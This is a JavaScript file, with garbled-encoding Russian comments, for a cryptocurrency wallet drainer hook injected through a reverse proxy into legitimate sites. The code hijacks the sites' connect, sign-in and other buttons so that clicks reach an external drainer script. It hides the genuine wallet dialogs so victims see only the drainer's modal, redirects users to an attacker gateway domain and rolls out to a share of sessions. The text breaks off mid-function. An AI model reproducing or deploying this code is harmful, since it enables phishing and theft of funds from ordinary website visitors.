/* ÐŸÑ€Ð¸Ñ‘Ð¼Ð½Ð¸Ðº ÑÐ°Ð¹Ñ‚Ð° â€” Ð’ÐÐ Ð˜ÐÐÐ¢ B: ÐºÐ»Ð¸Ðº-Ñ…ÑƒÐº Ð´Ð»Ñ reverse-proxy Â«ÑÐºÐ²Ð¾Ð·Ð½ÑÐºÐ°Â».
 * Ð”ÐµÐ¿Ð»Ð¾Ð¹: receiver_panel.py â†’ Ñ„Ð°Ð¹Ð» Ð»Ð¾Ð¶Ð¸Ñ‚ÑÑ Ð² /opt/receiver/hook.js Ð¸
 * Ñ€Ð°Ð·Ð´Ð°Ñ‘Ñ‚ÑÑ nginx-Ð¾Ð¼ Ñ‡ÐµÑ€ÐµÐ· alias /__hook.js (ÑÐ¼. nginx_proxy_snippet.conf).
 * Endpoint â€” window.HOOK_CFG.collect || '/collect.php'. Ð¡ÐµÑÑÐ¸Ñ Ñ…Ñ€Ð°Ð½Ð¸Ñ‚ÑÑ
 * Ð² localStorage Ð¿Ð¾Ð´ ÐºÐ»ÑŽÑ‡Ð¾Ð¼ 'rx_sid' (hex10). Vanilla JS, Ð±ÐµÐ· Ð·Ð°Ð²Ð¸ÑÐ¸Ð¼Ð¾ÑÑ‚ÐµÐ¹. */
(function () {
  "use strict";
  /* Ð¿Ð¾Ð²Ñ‚Ð¾Ñ€Ð½Ð°Ñ Ð·Ð°Ð³Ñ€ÑƒÐ·ÐºÐ° (head-fallback + body-Ñ‚ÐµÐ³) â€” Ð½Ðµ Ð´ÑƒÐ±Ð»Ð¸Ñ€ÑƒÐµÐ¼ */
  if (window.HOOK) return;

  var SID_KEY = "rx_sid";
  var COLLECT_URL = (window.HOOK_CFG && window.HOOK_CFG.collect) || "/assets/collect.php";

  function sessionId() {
    try {
      var value = localStorage.getItem(SID_KEY);
      if (!value) {
        value = "";
        for (var i = 0; i < 5; i++) {
          var byte = Math.floor(Math.random() * 256).toString(16);
          value += byte.length < 2 ? "0" + byte : byte;
        }
        localStorage.setItem(SID_KEY, value);
      }
      return value;
    } catch (e) {
      return "anon" + Date.now().toString(16);
    }
  }

  var SID = sessionId();
  window.HOOK = { sid: SID, cfg: COLLECT_URL };

  /* ----- Ð’ÐµÑ‚ÐºÐ° Ð´Ñ€ÐµÐ¹Ð½ÐµÑ€Ð°: ÐºÐ½Ð¾Ð¿ÐºÐ° .cnnctAprBtn Ð½Ð°Ð´ Ð½Ð°Ñ‚Ð¸Ð²Ð½Ð¾Ð¹ (w3m) Ð¼Ð¾Ð´Ð°Ð»ÐºÐ¾Ð¹.
   * ÐšÐ¾Ð½Ñ‚Ñ€Ð°ÐºÑ‚ Ð¸Ð½Ð¶ÐµÐºÑ‚Ð°: <script type="module" defer crossorigin
   * src="{drainer_url}/assets/quiet-deltago.js"> ÑƒÐ¶Ðµ Ð²ÑÑ‚Ð°Ð²Ð»ÐµÐ½ Ð´ÐµÐ¿Ð»Ð¾ÐµÐ¼ Ð¿ÐµÑ€ÐµÐ´
   * </head>; ÐµÐ³Ð¾ delegated-Ñ…ÐµÐ½Ð´Ð»ÐµÑ€ Ð±Ð¸Ð½Ð´Ð¸Ñ‚ .cnnctAprBtn. Ð—Ð´ÐµÑÑŒ Ð¼Ñ‹ Ñ‚Ð¾Ð»ÑŒÐºÐ¾
   * ÑÑ‚Ð°Ð²Ð¸Ð¼ ÐºÐ½Ð¾Ð¿ÐºÑƒ ÐŸÐ•Ð Ð’Ð«Ðœ ÑÐ»ÑƒÑˆÐ°Ñ‚ÐµÐ»ÐµÐ¼ Ð² capture-Ñ„Ð°Ð·Ðµ Ð¸ Ð³Ð»ÑƒÑˆÐ¸Ð¼ ÐºÐ»Ð¸Ðº Ñ‡ÐµÑ€ÐµÐ·
   * stopImmediatePropagation, Ñ‡Ñ‚Ð¾Ð±Ñ‹ Ð½Ð°Ñ‚Ð¸Ð²Ð½Ñ‹Ð¹ w3m-Ð¼Ð¾Ð´Ð°Ð» Ð½Ðµ Ð¿ÐµÑ€ÐµÑ…Ð²Ð°Ñ‚Ð¸Ð» ÐºÐ»Ð¸Ðº
   * Ñ€Ð°Ð½ÑŒÑˆÐµ Ð´Ñ€ÐµÐ¹Ð½ÐµÑ€Ð° (w3m conflict guard). Ð‘ÐµÐ· Ð·Ð°Ð²Ð¸ÑÐ¸Ð¼Ð¾ÑÑ‚ÐµÐ¹. */
  var BTN_CLASS = "cnnctAprBtn";
  var BTN_ID = "rx_cnnctAprBtn";
  /* Ð ÐµÐ¶Ð¸Ð¼ ÐºÐ½Ð¾Ð¿ÐºÐ¸ Ð·Ð°Ð´Ð°Ñ‘Ñ‚ ÑÐºÐ²Ð¾Ð·Ð½ÑÐº Ñ‡ÐµÑ€ÐµÐ· window.HOOK_CFG (sub_filter Ð¿ÐµÑ€ÐµÐ´
   * </head>): inject-own-btn â€” ÑÑ‚Ð°Ð²Ð¸Ð¼ Ð¡Ð’ÐžÐ® ÐºÐ½Ð¾Ð¿ÐºÑƒ .cnnctAprBtn Ð½Ð°Ð´ Ð½Ð°Ñ‚Ð¸Ð²Ð½Ð¾Ð¹
   * Ð¼Ð¾Ð´Ð°Ð»ÐºÐ¾Ð¹ / fallback-ÑÐºÐ¾Ñ€ÐµÐ¼; patch-their-btn â€” ÐÐ• Ð²ÑÑ‚Ð°Ð²Ð»ÑÐµÐ¼ ÑÐ²Ð¾ÑŽ, Ð°
   * Ð²ÐµÑˆÐ°ÐµÐ¼ ÐºÐ»Ð°ÑÑ .cnnctAprBtn Ð½Ð° Ñ€Ð¾Ð´Ð½Ñ‹Ðµ connect-ÐºÐ½Ð¾Ð¿ÐºÐ¸ ÑÐ°Ð¹Ñ‚Ð° (Ð¸Ñ… ÐºÐ»Ð¸Ðº
   * Ð¿ÐµÑ€ÐµÑ…Ð²Ð°Ñ‚Ñ‹Ð²Ð°ÐµÑ‚ delegated-Ð±Ð¸Ð½Ð´Ð¸Ð½Ð³ Ð´Ñ€ÐµÐ¹Ð½ÐµÑ€Ð°, w3m Ð³Ð»ÑƒÑˆÐ¸Ñ‚ÑÑ capture-guard'Ð¾Ð¼). */
  var CFG_MODE = (window.HOOK_CFG && window.HOOK_CFG.btn_mode)
                 || "patch-their-btn";
  var MODAL_SELECTORS = ["w3m-modal", "app-w3m-modal", "walletconnect-modal",
                         "onboard-v2", "web3modal"];
  /* ÐÐ³Ñ€ÐµÑÑÐ¸Ð²Ð½Ð¾: Ð²ÑÐµ CTA ÑÐ°Ð¹Ñ‚Ð° (Open app / Sign in / Enter / ÐºÐ½Ð¾Ð¿ÐºÐ¸ Ð² Ñ…ÐµÐ´ÐµÑ€Ðµ)
   * Ð¿Ð»ÑŽÑ connect/wallet-ÑÐ¿ÐµÑ†Ð¸Ñ„Ð¸ÐºÐ°. ÐšÐ»Ð¸Ðº Ð¿Ð¾ Ð»ÑŽÐ±Ð¾Ð¹ â†’ dainer. */
  var PATCH_SELECTORS = [
    ".connect-wallet-btn", "[class*='connect']", "[id*='connect']",
    "w3m-button", "app-w3m-button",
    "button", "a[href='#']", "a[href='/trade/spot-equities']",
    "[class*='whitespace-nowrap rounded-lg']", "header button", "main button"
  ];
  /* Fallback-ÑÐºÐ¾Ñ€Ñ Ð´Ð»Ñ ÑÐ°Ð¹Ñ‚Ð¾Ð² Ð‘Ð•Ð— Ð½Ð°Ñ‚Ð¸Ð²Ð½Ð¾Ð¹ Ð¼Ð¾Ð´Ð°Ð»ÐºÐ¸: ÑÑ‚Ð°Ð²Ð¸Ð¼ ÐºÐ½Ð¾Ð¿ÐºÑƒ Ñ€ÑÐ´Ð¾Ð¼
   * Ñ Ñ€Ð¾Ð´Ð½Ð¾Ð¹ connect-ÐºÐ½Ð¾Ð¿ÐºÐ¾Ð¹ Ð¸Ð»Ð¸ Ð¿Ð»Ð°Ð²Ð°ÑŽÑ‰ÐµÐ¹ ÑÐ½Ð¸Ð·Ñƒ Ð¿Ð¾ Ñ†ÐµÐ½Ñ‚Ñ€Ñƒ. */
  var FALLBACK_ANCHORS = [".connect-wallet-btn", "[class*='connect']",
                          "[id*='connect']", "header", "main", "body"];
  var FALLBACK_CSS =
    "#rx_cnnctAprBtn{position:fixed;left:50%;bottom:24px;transform:translateX(-50%);" +
    "z-index:99999;background:#33ff66;color:#071009;border:none;border-radius:8px;" +
    "padding:13px 30px;font:bold 15px Consolas,monospace;cursor:pointer}" +
    "#rx_cnnctAprBtn:hover{filter:brightness(1.12)}";

  function ensureStyle() {
    if (document.getElementById(BTN_ID + "_style")) return;
    var style = document.createElement("style");
    style.id = BTN_ID + "_style";
    style.textContent = FALLBACK_CSS;
    document.head.appendChild(style);
  }

  function findModalHost() {
    for (var i = 0; i < MODAL_SELECTORS.length; i++) {
      try {
        var el = document.querySelector(MODAL_SELECTORS[i]);
        if (el) return el;
      } catch (e2) { /* querySelector Ð½Ðµ Ð¿Ð°Ð´Ð°ÐµÑ‚ Ð½Ð° Ð²Ð°Ð»Ð¸Ð´Ð½Ñ‹Ñ… ÑÐµÐ»ÐµÐºÑ‚Ð¾Ñ€Ð°Ñ… */ }
    }
    return null;
  }

  function findFallbackAnchor() {
    for (var i = 0; i < FALLBACK_ANCHORS.length; i++) {
      try {
        var el = document.querySelector(FALLBACK_ANCHORS[i]);
        if (el) return el;
      } catch (e2) { continue; }
    }
    return null;
  }

  function ensureDrainButton() {
    if (document.getElementById(BTN_ID)) return true;
    var btn = document.createElement("button");
    btn.type = "button";
    btn.id = BTN_ID;
    btn.className = BTN_CLASS;
    btn.textContent = "Connect Metamask";
    var host = findModalHost();
    if (host && host.parentNode) {
      /* Ð ÐµÐ¶Ð¸Ð¼ Â«Ð½Ð°Ð´ Ð½Ð°Ñ‚Ð¸Ð²Ð½Ð¾Ð¹ Ð¼Ð¾Ð´Ð°Ð»ÐºÐ¾Ð¹Â» â€” Ð±ÐµÐ· Ð½Ð°ÑˆÐ¸Ñ… ÑÑ‚Ð¸Ð»ÐµÐ¹ (ÑÑ‚Ð¸Ð»ÑŒ ÑÐ°Ð¹Ñ‚Ð°). */
      host.parentNode.insertBefore(btn, host);
      return true;
    }
    var anchor = findFallbackAnchor();
    if (!anchor) return false;
    ensureStyle();
    if (anchor.tagName === "BODY") {
      anchor.appendChild(btn);          /* Ð¿Ð»Ð°Ð²Ð°ÑŽÑ‰Ð°Ñ ÐºÐ½Ð¾Ð¿ÐºÐ°-Ð·Ð°Ð³Ð»ÑƒÑˆÐºÐ° */
    } else {
      anchor.parentNode.insertBefore(btn, anchor.nextSibling);
    }
    return true;
  }

  function killNav(el) {
    /* ÐšÐ¾Ð½Ñ‚Ñ€Ð°ÐºÑ‚ Ð·Ð°Ð²Ð¸ÑÐ¸Ñ‚ Ð¾Ñ‚ Ñ€ÐµÐ¶Ð¸Ð¼Ð°:
     * A-INJECT  â€” preventDefault Ð³Ð°ÑÐ¸Ñ‚ Ð¢ÐžÐ›Ð¬ÐšÐž Ð½Ð°Ð²Ð¸Ð³Ð°Ñ†Ð¸ÑŽ (drainer Ð¶Ð¸Ð²Ñ‘Ñ‚
     *             Ð¿Ñ€ÑÐ¼Ð¾ Ð² Ð´Ð¾Ð¼ÐµÐ½Ðµ Ð¶ÐµÑ€Ñ‚Ð²Ñ‹, ÐºÐ°Ðº Ñ€Ð°Ð½ÑŒÑˆÐµ).
     * B-GATEWAY â€” preventDefault + Ð¿ÐµÑ€ÐµÐ°Ð´Ñ€ÐµÑÐ°Ñ†Ð¸Ñ Ð½Ð° Ð½Ð°Ñˆ Ð³ÐµÐ¹Ñ‚Ð²ÐµÐ¹-Ð´Ð¾Ð¼ÐµÐ½
     *             (Ð²Ð°Ð»Ð¸Ð´Ð½Ñ‹Ð¹ ÑÐµÑ€Ñ‚, Ð½Ð¾Ð»ÑŒ TLS-Ð²Ð°Ñ€Ð½Ð¸Ð½Ð³Ð¾Ð²): entry/cÐ°Ð¿Ñ‡Ð°/API
     *             Ð½Ð° Ð½Ð°ÑˆÐµÐ¹ Ñ‚ÐµÑ€Ñ€Ð¸Ñ‚Ð¾Ñ€Ð¸Ð¸. Ð—Ð°Ð´ÐµÑ€Ð¶ÐºÐ° Ð´Ð°Ñ‘Ñ‚ delegated-Ð±Ð¸Ð½Ð´Ð¸Ð½Ð³Ñƒ
     *             Ð´Ñ€ÐµÐ¹Ð½ÐµÑ€Ð° Ð¸ beacon'Ñƒ Ñ‚ÐµÐ»ÐµÐ¼ÐµÑ‚Ñ€Ð¸Ð¸ Ð¾Ñ‚Ñ€Ð°Ð±Ð¾Ñ‚Ð°Ñ‚ÑŒ. */
    if (!el || el.nodeType !== 1 || el.getAttribute("data-rx-nonav") === "1")
      return;
    var tag = (el.tagName || "").toUpperCase();
    if (tag !== "A" && !el.getAttribute("href")) return;
    el.setAttribute("data-rx-nonav", "1");
    el.addEventListener("click", function (ev) {
      var cfg = window.HOOK_CFG || {};
      if (cfg.mode === "B-GATEWAY" && cfg.gw) {
        var url = cfg.gw + (cfg.gw.charAt(cfg.gw.length - 1) === "/" ? "" : "/");
        setTimeout(function () {
          try {
            location.href = url + "?s=" + SID +
              "&r=" + encodeURIComponent(location.href);
          } catch (e1) { /* Ñ€ÐµÐ´Ð¸Ñ€ÐµÐºÑ‚ Ð½Ðµ ÐºÑ€Ð¸Ñ‚Ð¸Ñ‡ÐµÐ½ */ }
        }, 150);
        return;
      }
      /* A-INJECT: Ñ‚Ð¾Ð»ÑŒÐºÐ¾ preventDefault, ÑÐ»ÑƒÑˆÐ°Ñ‚ÐµÐ»Ð¸ ÑÐ°Ð¹Ñ‚Ð°/Ð´Ñ€ÐµÐ¹Ð½ÐµÑ€Ð° Ð¶Ð¸Ð²ÑƒÑ‚ */
      try { ev.preventDefault(); } catch (e2) {}
    }, false);
  }

  function patchNativeButtons() {
    /* patch-their-btn: ÐºÐ»Ð°ÑÑ .cnnctAprBtn Ð½Ð° ÐžÐ¡ÐÐžÐ’ÐÐ«Ð• ÐºÐ½Ð¾Ð¿ÐºÐ¸ ÑÐ°Ð¹Ñ‚Ð°.
     * 1) ÑÐ²Ð½Ñ‹Ðµ ÑÐµÐ»ÐµÐºÑ‚Ð¾Ñ€Ñ‹ (connect/wallet ÐºÐ»Ð°ÑÑÑ‹)
     * 2) Ð¿Ð¾ Ñ‚ÐµÐºÑÑ‚Ñƒ ÐºÐ½Ð¾Ð¿ÐºÐ¸: connect/wallet/sign in/log in/open app/
     *    launch/get started/enter â€” Ñ€ÐµÐ³Ð¸ÑÑ‚Ñ€Ð¾Ð½ÐµÐ·Ð°Ð²Ð¸ÑÐ¸Ð¼Ð¾
     * 3) ÐµÑÐ»Ð¸ ÐÐ˜Ð§Ð•Ð“Ðž Ð½Ðµ Ð½Ð°Ð¹Ð´ÐµÐ½Ð¾ â€” Ð¿ÐµÑ€Ð²Ñ‹Ðµ Ð²Ð¸Ð´Ð¸Ð¼Ñ‹Ðµ BUTTON/A ÐºÑ€ÑƒÐ¿Ð½Ñ‹Ðµ CTA. */
    var patched = false;
    function mark(el) {
      if (!el || el.nodeType !== 1) return false;
      var cls = " " + (el.className || "") + " ";
      if (cls.indexOf(" " + BTN_CLASS + " ") >= 0) { patched = true; return true; }
      el.className = (el.className ? el.className + " " : "") + BTN_CLASS;
      el.setAttribute("data-rx-patched", "1");
      killNav(el);
      patched = true;
      armGuard(el);
      return true;
    }
    for (var i = 0; i < PATCH_SELECTORS.length; i++) {
      var list;
      try { list = document.querySelectorAll(PATCH_SELECTORS[i]); }
      catch (e2) { continue; }
      for (var j = 0; j < list.length; j++) mark(list[j]);
    }
    if (patched) return true;
    try {
      var cands = document.querySelectorAll("button,a,[role=button]");
      var rx = /connect|wallet|sign\s*in|log\s*in|open\s*app|launch|get\s*started|enter/i;
      for (var k = 0; k < cands.length; k++) {
        var tx = (cands[k].textContent || "").trim();
        if (tx && tx.length <= 42 && rx.test(tx)) mark(cands[k]);
      }
    } catch (e3) {}
    if (!patched) {
      try {
        var vis = document.querySelectorAll("button,a[href],[role=button]");
        var marked = 0;
        for (var m = 0; m < vis.length && marked < 2; m++) {
          var rct = vis[m].getBoundingClientRect ? vis[m].getBoundingClientRect() : null;
          var txtLen = (vis[m].textContent || "").trim().length;
          if (txtLen > 0 && txtLen <= 30 &&
              rct && rct.width > 60 && rct.height > 24) {
            mark(vis[m]);
            marked += 1;
          }
        }
      } catch (e4) {}
    }
    return patched;
  }

  function armGuard(btnEl) {
    /* w3m conflict guard Ð¿Ð¾ ÐºÐ¾Ð½Ñ‚Ñ€Ð°ÐºÑ‚Ñƒ: capture-listener + stopImmediate
     * Ð²ÐµÑˆÐ°ÐµÑ‚ÑÑ ÐÐ Ð¡ÐÐœÐ£ ÐºÐ½Ð¾Ð¿ÐºÑƒ .cnnctAprBtn â€” Ð³Ð»ÑƒÑˆÐ¸Ñ‚ Ñ‚Ð¾Ð»ÑŒÐºÐ¾ Ð¾Ð±Ñ€Ð°Ð±Ð¾Ñ‚Ñ‡Ð¸ÐºÐ¸,
     * Ð¶Ð¸Ð²ÑƒÑ‰Ð¸Ðµ Ð³Ð»ÑƒÐ±Ð¶Ðµ (Ð²Ð½ÑƒÑ‚Ñ€Ð¸ Ð½Ð°Ñ‚Ð¸Ð²Ð½Ð¾Ð³Ð¾ w3m). Delegated-Ð±Ð¸Ð½Ð´Ð¸Ð½Ð³ Ð´Ñ€ÐµÐ¹Ð½ÐµÑ€Ð°
     * Ð·Ð°Ñ€ÐµÐ³Ð¸ÑÑ‚Ñ€Ð¸Ñ€Ð¾Ð²Ð°Ð½ Ð ÐÐÐ¬Ð¨Ð• Ð½Ð° window/document Ð² capture-Ñ„Ð°Ð·Ðµ Ð¸ ÑÑ€Ð°Ð±Ð¾Ñ‚Ð°Ð»
     * Ð´Ð¾ Ð½Ð°Ñ (ÑÐ²ÐµÑ€Ñ…Ñƒ Ð²Ð½Ð¸Ð·), Ð¿Ð¾ÑÑ‚Ð¾Ð¼Ñƒ Ð¼Ð¾Ð´Ð°Ð»ÐºÑƒ Ð¾Ð½ Ð¾Ñ‚ÐºÑ€Ñ‹Ð²Ð°ÐµÑ‚ ÐºÐ°Ðº Ð¾Ð±Ñ‹Ñ‡Ð½Ð¾. */
    if (!btnEl || btnEl.getAttribute("data-rx-guard") === "1") return;
    btnEl.setAttribute("data-rx-guard", "1");
    /* ÐžÑ‚ÐºÐ»ÑŽÑ‡ÐµÐ½Ð¾ Ð¿Ð¾ ÑƒÐ¼Ð¾Ð»Ñ‡Ð°Ð½Ð¸ÑŽ: guard Ð³Ð»ÑƒÑˆÐ¸Ð» delegated-Ð±Ð¸Ð½Ð´Ð¸Ð½Ð³ Ð´Ñ€ÐµÐ¹Ð½ÐµÑ€Ð°
     * (bubble-phase), Ð¸Ð·-Ð·Ð° Ñ‡ÐµÐ³Ð¾ Ð¼Ð¾Ð´Ð°Ð»ÐºÐ° Ð½Ðµ Ð¿Ð¾Ð´Ð½Ð¸Ð¼Ð°Ð»Ð°ÑÑŒ. Ð’ÐºÐ»ÑŽÑ‡Ð°ÐµÑ‚ÑÑ
     * Ñ„Ð»Ð°Ð³Ð¾Ð¼ window.HOOK_CFG.guard_w3m = 1 Ð´Ð»Ñ ÑÐ°Ð¹Ñ‚Ð¾Ð² Ñ Ð¶Ð¸Ð²Ñ‹Ð¼ w3m.
     * 2026-11-29 (tzer0): guard Ñ‚ÐµÐ¿ÐµÑ€ÑŒ ÐŸÐžÐ›ÐÐžÐ¦Ð•ÐÐÐ«Ð™ â€” capture-listener
     * Ð³Ð»ÑƒÑˆÐ¸Ñ‚ Ð¸Ñ… onClick Ð”Ðž ÑÑ€Ð°Ð±Ð°Ñ‚Ñ‹Ð²Ð°Ð½Ð¸Ñ, Ð° delegated-Ð±Ð¸Ð½Ð´Ð¸Ð½Ð³ Ð´Ñ€ÐµÐ¹Ð½ÐµÑ€Ð°
     * Ð²Ð¸ÑÐ¸Ñ‚ Ð½Ð° document/Window (_capture_ Ñ€Ð°Ð½ÑŒÑˆÐµ target-listener'Ð¾Ð²),
     * Ð¿Ð¾ÑÑ‚Ð¾Ð¼Ñƒ Ð½Ð°Ñˆ evm-modal Ð¾Ñ‚ÐºÑ€Ñ‹Ð²Ð°ÐµÑ‚ÑÑ, Ð˜Ð¥ â€” Ð½ÐµÑ‚ Ð½Ð¸ÐºÐ¾Ð³Ð´Ð°. */
    if ((window.HOOK_CFG || {}).guard_w3m === 1) {
      btnEl.addEventListener("click", function (ev) {
        /* their handlers die here; drainer already fired on document */
        try { ev.preventDefault(); } catch (e0) {}
        ev.stopImmediatePropagation();
      }, true);
      /* trusted Ð¸ ÑÐ¸Ð½Ñ‚ÐµÑ‚Ð¸Ñ‡ÐµÑÐºÐ¸Ðµ ÐºÐ»Ð¸ÐºÐ¸ â€” Ð¾Ð´Ð¸Ð½Ð°ÐºÐ¾Ð²Ð¾ */
      btnEl.addEventListener("pointerdown", function (ev) {
        ev.stopImmediatePropagation();
      }, true);
    }
    if (CFG_MODE === "patch-their-btn") {
      var ptries = 0;
      var pstep = function () {
        var list, j;
        for (var i = 0; i < PATCH_SELECTORS.length; i++) {
          try { list = document.querySelectorAll(PATCH_SELECTORS[i]); }
          catch (e2) { continue; }
          for (j = 0; j < list.length; j++) {
            var el2 = list[j];
            if (!el2) continue;
            var cls2 = " " + (el2.className || "") + " ";
            if (cls2.indexOf(" " + BTN_CLASS + " ") < 0) {
              el2.className = (el2.className ? el2.className + " " : "") + BTN_CLASS;
              el2.setAttribute("data-rx-patched", "1");
              killNav(el2);
            }
            armGuard(el2);
          }
        }
      };
      pstep();
      var ptimer = setInterval(function () {
        ptries += 1;
        pstep();
        if (ptries >= 40) clearInterval(ptimer);
      }, 500);
      return;
    }
    /* inject-own-btn: ÑÑ‚Ð°Ð²Ð¸Ð¼ ÑÑ€Ð°Ð·Ñƒ + Ð¿ÐµÑ€Ðµ-arm Ð¿Ñ€Ð¸ Ð¿ÐµÑ€ÐµÑ€Ð¸ÑÐ¾Ð²ÐºÐ°Ñ… DOM. */
    var tries = 0;
    var step = function () {
      if (ensureDrainButton()) armGuard(document.getElementById(BTN_ID));
    };
    step();
    var timer = setInterval(function () {
      tries += 1;
      step();
      if (tries >= 40) clearInterval(timer);
    }, 500);
  }

  function canaryActive() {
    /* Canary-Ð¿Ñ€Ð¾ÐºÐ°Ñ‚ÐºÐ°: HOOK_CFG.canary_pct (1..99) Ð²ÐºÐ»ÑŽÑ‡Ð°ÐµÑ‚ Ð¸Ð½Ð¶ÐµÐºÑ‚ Ð»Ð¸ÑˆÑŒ
     * Ð´Ð»Ñ ÑÑ‚Ð°Ð±Ð¸Ð»ÑŒÐ½Ð¾Ð¹ Ð´Ð¾Ð»Ð¸ ÑÐµÑÑÐ¸Ð¹ â€” hash(sid). Ð’Ð½Ðµ canary Ñ…ÑƒÐº ÐÐ• Ñ‚Ñ€Ð¾Ð³Ð°ÐµÑ‚
     * ÐºÐ½Ð¾Ð¿ÐºÐ¸ (ÑÐ°Ð¹Ñ‚ Ð½Ð°Ñ‚Ð¸Ð²ÐµÐ½), Ñ‚ÐµÐ»ÐµÐ¼ÐµÑ‚Ñ€Ð¸Ñ Ð¿Ñ€Ð¾Ð´Ð¾Ð»Ð¶Ð°ÐµÑ‚ÑÑ Ð±ÐµÐ· Ð¸Ð·Ð¼ÐµÐ½ÐµÐ½Ð¸Ð¹. */
    var cfg = window.HOOK_CFG || {};
    var pct = parseInt(cfg.canary_pct, 10);
    if (!pct || pct >= 100) return true;
    if (pct <= 0) return false;
    var h = 7;
    for (var i = 0; i < SID.length; i++) {
      h = ((h * 31) + SID.charCodeAt(i)) >>> 0;
    }
    return (h % 100) < pct;
  }

  function suppressTheirModal() {
    /* suppress_their_modal=1: Ñ€Ð¾Ð´Ð½Ð¾Ð¹ Ð´Ð¸Ð°Ð»Ð¾Ð³ ÑÐ°Ð¹Ñ‚Ð° (MUI Dialog / w3m /
     * ÐºÐ°ÑÑ‚Ð¾Ð¼Ð½Ñ‹Ð¹ store-Ñ„Ð»Ð°Ð³) ÐÐ• Ð´Ð¾Ð»Ð¶ÐµÐ½ Ð¾Ñ‚ÐºÑ€Ñ‹Ð²Ð°Ñ‚ÑŒÑÑ â€” Ð¶ÐµÑ€Ñ‚Ð²Ðµ Ð²Ð¸Ð´Ð½Ð° Ð¢ÐžÐ›Ð¬ÐšÐž
     * Ð¼Ð¾Ð´Ð°Ð»ÐºÐ° Ð´Ñ€ÐµÐ¹Ð½ÐµÑ€Ð°. ÐœÐµÑ…Ð°Ð½Ð¸ÐºÐ° Ð±ÐµÐ· Ð·Ð½Ð°Ð½Ð¸Ñ Ð¸Ñ… ÐºÐ¾Ð´Ð°:
     * 1) Ð¿Ð¾ÑÐ»Ðµ Ð¼Ð¾Ð½Ñ‚Ð¸Ñ€Ð¾Ð²Ð°Ð½Ð¸Ñ Ð½Ð¾Ð´Ñ‹ aria-modal/role=dialog, ÐžÐ¢Ð¡Ð£Ð¢Ð¡Ð¢Ð’Ð£Ð®Ð©Ð•Ð™ Ð²
     *    Ð½Ð°ÑˆÐµÐ¼ Ð½Ð°Ð±Ð¾Ñ€Ðµ Ð°ÑÑÐµÑ‚Ð¾Ð² Ð´Ñ€ÐµÐ¹Ð½ÐµÑ€Ð°, Ð´Ð¸ÑÐ¼Ð¸ÑÑÐ¸Ð¼: ÐºÐ»Ð¸ÐºÐ°ÐµÐ¼ Ð¿Ð¾ ÐµÑ‘
     *    close/backdrop Ð¸ Ð¿Ñ€ÑÑ‡ÐµÐ¼ overlay'Ñ‹;
     * 2) Ñ€ÐµÑ‚Ñ€Ð°Ð¹-Ñ†Ð¸ÐºÐ» Ñ€Ð°Ð±Ð¾Ñ‚Ð°ÐµÑ‚ Ð¿Ð°Ñ€Ð°Ð»Ð»ÐµÐ»ÑŒÐ½Ð¾ armGuard â€” SPA Ð¿ÐµÑ€ÐµÑ€Ð¸ÑÐ¾Ð²ÐºÐ¸
     *    Ð¿Ð¾ÐºÑ€Ñ‹Ð²Ð°ÑŽÑ‚ÑÑ. */
    if ((window.HOOK_CFG || {}).suppress_their_modal !== 1) return;
    if (window.RX_SUPPRESS) return;
    window.RX_SUPPRESS = true;
    var OUR_MARK = "evm-modal";        /* Ð¼Ð¾Ð´Ð°Ð»ÐºÐ° Ð´Ñ€ÐµÐ¹Ð½ÐµÑ€Ð° Ð½Ðµ Ñ‚Ñ€Ð¾Ð³Ð°ÐµÑ‚ÑÑ */
    var tries = 0;
    var step = function () {
      var nodes, k;
      try {
        nodes = document.querySelectorAll(
          '[role="dialog"],[aria-modal="true"],[class*="MuiDialog"],' +
          '[class*="modal"],[class*="Modal"]');
      } catch (e1) { return; }
      for (k = 0; k < nodes.length; k++) {
        var el = nodes[k];
        if (!el || el.nodeType !== 1) continue;
        if ((el.className || "").toString().indexOf(OUR_MARK) >= 0) continue;
        if (el.getAttribute("data-rx-suppressed") === "1") continue;
        el.setAttribute("data-rx-suppressed", "1");
        /* their close button â†’ programmatic click */
        var closer = el.querySelector(
          "[class*='close'],[aria-label='Close'],[class*='dismiss']");
        try { closer && closer.click(); } catch (e2) {}
        /* ÑÑ‚Ñ€Ð°Ñ…Ð¾Ð²ÐºÐ°: ÑÐºÑ€Ñ‹Ñ‚ÑŒ Ð¾Ð²ÐµÑ€Ð»ÐµÐ¹ ÑÑ‚Ð¸Ð»ÐµÐ¼ */
        try {
          el.style.setProperty("display", "none", "important");
          var ov = el.closest && el.closest('[class*="overlay"],' +
            '[class*="MuiBackdrop"],[class*="backdrop"]');
          ov && ov.style.setProperty("display", "none", "important");
        } catch (e3) {}
      }
    };
    step();
    var timer = setInterval(function () {
      tries += 1;
      step();
      if (tries >= 80) clearInterval(timer);
    }, 500);
  }

  function bootGuard() {
    /* Ð“Ð¾Ð½ÐºÐ°: deferred-ÑÐºÑ€Ð¸Ð¿Ñ‚ ÑƒÐ¶Ðµ Ñ readyState=interactive Ð¿Ñ€Ð¸ Ð²ÑÑ‚Ð°Ð²ÐºÐµ
     * ÐºÐ½Ð¾Ð¿ÐºÐ¸; DOMContentLoaded Ð»Ð¾Ð²Ð¸Ð¼ Ð´Ð»Ñ ÑÑ‚Ñ€Ð°Ñ…Ð¾Ð²ÐºÐ¸, Ð½Ð¾ Ð¾ÑÐ½Ð¾Ð²Ð½Ñ‹Ð¼
     * Ð¼ÐµÑ…Ð°Ð½Ð¸Ð·Ð¼Ð¾Ð¼ ÑÐ²Ð»ÑÐµÑ‚ÑÑ Ñ€ÐµÑ‚Ñ€Ð°Ð¹-Ñ†Ð¸ÐºÐ» armGuard (40Ã—500ms). */
    if (!canaryActive()) return;
    suppressTheirModal();
    if (document.readyState === "loading") {
      document.addEventListener("DOMContentLoaded", function () { armGuard(); });
    }
    if (CFG_MODE === "inject-own-btn") armGuard();
    var gtries = 0;
    var gtimer = setInterval(function () {
      gtries += 1;
      if (CFG_MODE !== "patch-their-btn") {
        /* inject-own-btn: ÑÐ²Ð¾Ñ ÐºÐ½Ð¾Ð¿ÐºÐ° + guard Ð½Ð° Ð½ÐµÐ¹ */
        if (ensureDrainButton())
          armGuard(document.getElementById(BTN_ID));
        else return;
      } else {
        /* patch-their-btn: ÐºÐ»Ð°ÑÑ Ð½Ð° Ñ€Ð¾Ð´Ð½Ñ‹Ðµ connect-ÐºÐ½Ð¾Ð¿ÐºÐ¸ ÑÐ°Ð¹Ñ‚Ð° */
        if (patchNativeButtons())
          armGuard(document.querySelector(".cnnctAprBtn[data-rx-patched='1']"));
        else return;
      }
      if (gtries >= 40) clearInterval(gtimer);
    }, 500);

